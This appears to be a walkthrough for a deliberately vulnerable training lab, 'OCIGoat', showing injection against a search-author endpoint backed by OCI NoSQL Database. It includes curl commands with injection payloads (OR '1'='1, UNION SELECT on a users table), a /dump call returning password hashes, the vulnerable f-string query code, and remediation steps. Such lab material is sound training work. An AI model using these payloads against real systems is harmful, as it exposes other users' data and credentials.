# NoSQL Injection via search-author

## Objective

Exploit a **NoSQL injection** vulnerability in the `search-author` endpoint to extract data from the OCI NoSQL Database, including user credentials and posts belonging to other authors.

## Prerequisites

- Access to the OCIGoat Module 1 API Gateway URL
- `curl` or a REST client (e.g., Postman)

## Steps

### 1. Normal Search

Perform a legitimate search to understand the endpoint behavior:

```bash
curl -X POST "${API_GATEWAY_URL}/search-author" \
  -H "Content-Type: application/json" \
  -d '{"author": "Alice Johnson"}'
```

**Expected Response:**

```json
{
  "posts": [
    {
      "id": "post-001",
      "title": "Getting Started with OCI",
      "author": "Alice Johnson",
      "content": "...",
      "status": "published"
    }
  ]
}
```

### 2. Inject a Simple NoSQL Injection Payload

The backend constructs queries using string formatting. Inject a SQL-like payload to modify the query logic:

```bash
curl -X POST "${API_GATEWAY_URL}/search-author" \
  -H "Content-Type: application/json" \
  -d '{"author": "' OR '1'='1"}'
```

This modifies the query from:

```sql
SELECT * FROM posts WHERE author = 'Alice Johnson'
```

to:

```sql
SELECT * FROM posts WHERE author = '' OR '1'='1'
```

**Expected Response:** All posts from all authors are returned.

### 3. Extract Posts from Specific Authors

Target a specific author by injecting a condition:

```bash
curl -X POST "${API_GATEWAY_URL}/search-author" \
  -H "Content-Type: application/json" \
  -d '{"author": "' OR author LIKE '%admin' --"}'
```

### 4. Union-Based Data Extraction

Use the `handle_xss` endpoint, which also constructs queries unsafely, to extract data from different tables:

```bash
curl -X POST "${API_GATEWAY_URL}/xss" \
  -H "Content-Type: application/json" \
  -d '{"search": "' UNION SELECT * FROM ocigoat-blog-users --"}'
```

This attempts to read from the users table via the XSS search endpoint.

### 5. Enumerate User Credentials

Combine with the `/dump` endpoint to extract the full user table including password hashes:

```bash
curl -X GET "${API_GATEWAY_URL}/dump"
```

**Expected Response:**

```json
{
  "users": [
    {
      "email": "alice@example.com",
      "password": "$2b$10$...",
      "name": "Alice Johnson",
      "role": "user"
    }
  ],
  "posts": [...]
}
```

## Expected Output

- All posts returned regardless of author (injection confirms success)
- User records with bcrypt password hashes accessible via `/dump`
- Ability to read data from any table in the NoSQL database

## Explanation

### Why It Works

The `handle_search_author` function in `func.py` constructs NoSQL queries using Python f-string formatting:

```python
def handle_search_author(data):
    author = data.get("author", "")
    sql = f"SELECT * FROM {TABLE_POSTS} WHERE author = '{author}'"
    posts = query_nosql(TABLE_POSTS, sql)
```

The `author` parameter is inserted directly into the SQL statement without parameterized queries or input validation. An attacker can break out of the intended query structure by injecting SQL operators.

The same pattern exists in `handle_xss`:

```python
sql = f"SELECT * FROM {TABLE_POSTS} WHERE content LIKE '%{query}%'"
```

### OCI Context

OCI NoSQL Database supports a SQL-like query language. The application uses the `oci.nosql.NosqlClient` to execute these queries via `query_rows()`. The OCI Function has `manage nosql-tables` permissions through its dynamic group policy, meaning the injected queries execute with full table access within the compartment.

### Attack Chain

```
Attacker sends crafted author parameter
        │
        ▼
POST /search-author → API Gateway → OCI Function
        │
        ▼
f-string builds: SELECT * FROM posts WHERE author = '' OR '1'='1'
        │
        ▼
OCI NoSQL returns all rows
        │
        ▼
Attacker enumerates all data in the database
```

### Remediation

1. **Use parameterized queries:** Replace f-string formatting with bind variables in OCI NoSQL queries.
2. **Input validation:** Whitelist allowed characters for search inputs.
3. **Principle of least privilege:** Restrict the function's dynamic group to `read` operations on NoSQL tables instead of `manage`.
